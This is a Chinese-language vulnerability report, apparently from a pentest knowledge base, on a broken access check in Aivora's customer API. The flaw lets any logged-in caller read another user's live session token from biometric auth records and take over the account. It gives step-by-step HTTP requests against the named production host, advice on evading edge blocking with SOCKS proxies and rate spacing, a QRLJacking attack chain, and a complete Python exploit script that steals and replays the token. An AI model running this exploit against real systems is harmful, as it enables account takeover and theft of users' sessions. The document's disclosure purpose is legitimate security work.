# Aivora customer-svc 生物识别 auth/result 读侧无归属校验 → 他人活会话票泄露（账户接管）

## 0. 结论一句话
`POST /customer/api/user/auth/result` 只按 `body.scanQrcodeString`（`biometric_verification_` + 32hex）检索记录，
**不校验调用者是否为该记录 uid，也不校验 scanAuthId 归属**；而 `POST /customer/api/user/passkey/result`
写入的记录会把写入方上报的 `token` 原样落库（真实客户端写入时就是自己的 64hex Exchange-Token）。
结果：任意持票账号只要知道某条记录的 32hex scanAuthId，就能读回**他人**的 64hex 活会话票，
并直接作为 `Exchange-Token` 调 `/customer/api/common/getUserInfo` 验活 → **账户接管**。

与 KB `aivora-customer-passkey-result-uid-unbound-bac-write`（entry 1142，写侧 uid 未绑定，medium）的关系：
1142 是写入侧前置原语，且明确写了“读侧仍需票、token 由客户端上报、本原语本身不构成 ATO”；
本条坐实了 1142 留的尾巴——**读侧同样缺归属校验，且 token 是可用凭据**，危害升级为 critical。

## 1. 前置条件
1. 两个自控可登录账号：
   - C = 记录所有者（被读方），持服务端签发的 64hex Exchange-Token；
   - A = 读方（调用者），持另一枚 64hex Exchange-Token。
2. 读方已知目标记录的 32hex `scanAuthId`（即生物识别二维码内容）。
   - 本轮为写入方生成、两个自控账号间共享；**第三方获知途径未验证**（QRLJacking 场景的典型可获取物）。
3. 请求头最少需要：
   ```
   Content-Type: application/json
   Exchange-Token: <票>
   Accept: */*
   ```
   （api.aivora.com 应用层直连即可。若边缘拦截，再补抓包原值的
   `Origin: https://www.aivora.com`、`Referer`、`Exchange-Client`、`Exchange-Device-Type`、
   `Exchange-Language`、`X-Web-Version`——后者随版本变化。）
4. 出口：直连常被边缘按客户端 IP 拦，需一条可用 SOCKS 出口；逐发 ≥3.5s；全程不需要 Cookie。

## 2. 机制
- 表结构层面，每条生物识别记录含：`id / uid / authResult / authType / validateType / token / passkeyToken / requestId / ctime / mtime`。
- 写入接口（`passkey/result`）对 `uid` 与 `token` 都只做“客户端自报、原样落库”；
- 读取接口（`auth/result`）的查询键只有 `scanAuthId`，**没有 `where uid = <调用者>` 这一层**；
- 因此读侧是纯粹的“按不透明键查记录”，键一旦泄露，记录内所有字段（含 token）全部回显。

## 3. 复现（四步，全部自控）

### 3.0 信道与票据正控
```
GET /spot/api/sapi/v1/head HTTP/1.1
Host: api.aivora.com
Accept: */*
→ HTTP/1.1 200 OK / 66B

GET /customer/api/common/getUserInfo HTTP/1.1
Host: api.aivora.com
Exchange-Token: <C真票>
Accept: */*
→ HTTP/1.1 200 OK / 127B
{"code":"0","msg":"Succeed","data":{"uid":<C_UID>,"inviteCode":"...","nickname":"..."}}

GET /customer/api/common/getUserInfo HTTP/1.1
Host: api.aivora.com
Exchange-Token: <A真票>
Accept: */*
→ HTTP/1.1 200 OK / 127B
{"code":"0","msg":"Succeed","data":{"uid":<A_UID>,...}}
```

### 3.1 用 C 票写入一条含 C 真票的记录（模拟真实客户端落库）
```
POST /customer/api/user/passkey/result HTTP/1.1
Host: api.aivora.com
Exchange-Token: <C真票>
Content-Type: application/json

{"uid":<C_UID>,"authResult":true,"authType":"1","validateType":"2","passkeyToken":"<随机64hex>","token":"<C真票>","scanAuthId":"<RA_随机32hex>"}
```
```
HTTP/1.1 200 OK / 64B / sha16=0e8c38dd4284f70c
{"code":"0","msg":"Succeed","data":1}
```
记录 id=106（本环境实测值）。

### 3.2 用 A 票（调用者 ≠ 记录 uid）越权读
```
POST /customer/api/user/auth/result HTTP/1.1
Host: api.aivora.com
Exchange-Token: <A真票>
Content-Type: application/json

{"scanQrcodeString":"biometric_verification_<RA_随机32hex>"}
```
```
HTTP/1.1 200 OK / 398B / sha16=1a23571d7c027791
{"code":"0","msg":"Succeed","data":{
  "id":106,"authResult":true,"authType":1,"uid":<C_UID>,
  "requestId":"<32hex>","validateType":2,
  "token":"<64hex>","passkeyToken":"<64hex>",
  "ctime":...,"mtime":...
}}
```
关键比对：`data.token` 长度 = 64，其 sha16 = **C 真票的 sha16**（本环境 72bd0f6daad60111）；
A 真票的 sha16 不同（c7f33e623a2f2a35）——排除“回显调用者自己的票”。

### 3.3 验活（决定性一步）
```
GET /customer/api/common/getUserInfo HTTP/1.1
Host: api.aivora.com
Exchange-Token: <上一步回读到的 data.token>
Accept: */*
```
```
HTTP/1.1 200 OK / 127B
{"code":"0","msg":"Succeed","data":{"uid":<C_UID>,...}}
```
⇒ 回读到的他人 token 是 C 的**真实可用会话凭据**，A 已可完全以 C 身份操作。

## 4. 判据（缺一不可）
1. 票据正控：C 票与 A 票分别能 `getUserInfo` 到各自 uid（证明票有效、uid 不同）。
2. 写侧成功：C 票写 `passkey/result` 返回 `{"code":"0",...,"data":1}`。
3. 越权读成立：A 票读回 `data.uid == C_UID`（调用者 ≠ 记录 uid），且 `data.token` 与 C 真票逐字节一致。
4. ATO 成立：回读 token 作 `Exchange-Token` 打 `getUserInfo` 回 `uid == C_UID`。
5. 负控：不带票读同 scanAuthId → `{"code":"10002","msg":"Not-logged-in"}`（排除“完全开放的匿名接口”）。

## 5. 失败时的常见原因
| 现象 | 原因 |
|---|---|
| 78B / `{"code":"10002","msg":"Not-logged-in"}` | 漏发 `Exchange-Token` 头（最常见的假阴性，本轮曾踩到） |
| 118B / `{"code":"10001"}` | 同一 scanAuthId 已被使用（重复键冲突），换全新随机 32hex 即可 |
| 读回 `data.token` 为空串 | 该记录写入方上报的就是空串；服务端不按 uid 回填（见 KB 1142） |
| 404 / `data:null` | scanQrcodeString 不是 `biometric_verification_`+32hex 形态，或记录已不存在 |
| 403 / 000 / 100106 | 出口被边缘拦或票失效：换 SOCKS 出口、拉开发间隔 |

## 6. 边界与危害（别夸大）
- **读侧仍需有效票**：匿名 → 10002。缺口精确在“记录归属未与调用者绑定”，不是匿名开放。
- **token 完全由客户端上报**：记录内有无可用 token 取决于写入方是谁。
  真实攻击链是 QRLJacking：受害者客户端扫生物识别二维码时把自己的真票写进记录，
  攻击者拿二维码内容（=scanAuthId）轮询 `auth/result` 即取走该票。
- 本轮**未验证**第三方获知 32hex scanAuthId 的途径（两个自控账号间共享完成证明）。
- 本轮**未触发**提现 / 下单 / 改密等资金或状态变更动作；ATO 以 `getUserInfo` 回显他人 uid 验活为准。

## 7. 可复用脚本（python3 + requests，SOCKS 出口）
```python
#!/usr/bin/env python3
# 用法: python aivora_auth_result_read_bac.py <A_TOKEN> <A_UID> <C_TOKEN> <C_UID> [socks5h://ip:port]
import sys, time, json, secrets, hashlib, requests

A_TOKEN, A_UID, C_TOKEN, C_UID = sys.argv[1], int(sys.argv[2]), sys.argv[3], int(sys.argv[4])
PROXY = sys.argv[5] if len(sys.argv) > 5 else None
BASE = "https://api.aivora.com"

S = requests.Session(); S.trust_env = False
if PROXY:
    S.proxies = {"http": PROXY, "https": PROXY}
S.verify = False

def call(method, path, token, body=None):
    h = {"Accept": "*/*", "Exchange-Token": token}
    if body is not None:
        h["Content-Type"] = "application/json"
    r = S.request(method, BASE + path, headers=h,
                  data=None if body is None else json.dumps(body), timeout=30)
    time.sleep(3.5)                      # 限速，别被边缘封
    return r.status_code, len(r.content), r.text

def sha16(s):
    return hashlib.sha256(s.encode()).hexdigest()[:16]

def uid_of(tok):                          # 票据正控 / 验活
    st, n, t = call("GET", "/customer/api/common/getUserInfo", tok)
    print("getUserInfo", st, n, sha16(t), t[:160])
    try:
        return json.loads(t)["data"]["uid"]
    except Exception:
        return None

# 0) 信道 + 正控
print("head:", call("GET", "/spot/api/sapi/v1/head", A_TOKEN)[:2])
assert uid_of(A_TOKEN) == A_UID, "A 票无效或 uid 不符"
assert uid_of(C_TOKEN) == C_UID, "C 票无效或 uid 不符"
print("C token sha16 =", sha16(C_TOKEN))

# 1) 用 C 票写入一条含 C 真票的记录（模拟真实客户端落库）
ra = secrets.token_hex(16)
st, n, t = call("POST", "/customer/api/user/passkey/result", C_TOKEN, {
    "uid": C_UID, "authResult": True, "authType": "1", "validateType": "2",
    "passkeyToken": secrets.token_hex(32), "token": C_TOKEN, "scanAuthId": ra})
print("write:", st, n, sha16(t), t[:160])
assert '"code":"0"' in t or '"code": "0"' in t, "写入失败（10001=重复键请换 RA）"

# 2) A 票（调用者 != 记录 uid）越权读
st, n, t = call("POST", "/customer/api/user/auth/result", A_TOKEN,
                {"scanQrcodeString": "biometric_verification_" + ra})
print("read:", st, n, sha16(t), t[:400])
d = json.loads(t)["data"]
print("record uid =", d["uid"], "caller uid =", A_UID, "token sha16 =", sha16(d.get("token", "")))
assert d["uid"] == C_UID, "未越权（记录 uid 不等于 C_UID）"
assert d.get("token") and sha16(d["token"]) == sha16(C_TOKEN), "回读 token 不是 C 真票"

# 3) 验活：回读 token 直接当会话凭据
print("verify uid =", uid_of(d["token"]))
```
判定：write 为 code 0；read 的 `data.uid == C_UID` 且 `data.token` sha16 == C 真票；
verify 回 `C_UID` ⇒ 读侧无归属校验 + 他人活票可复用（ATO）。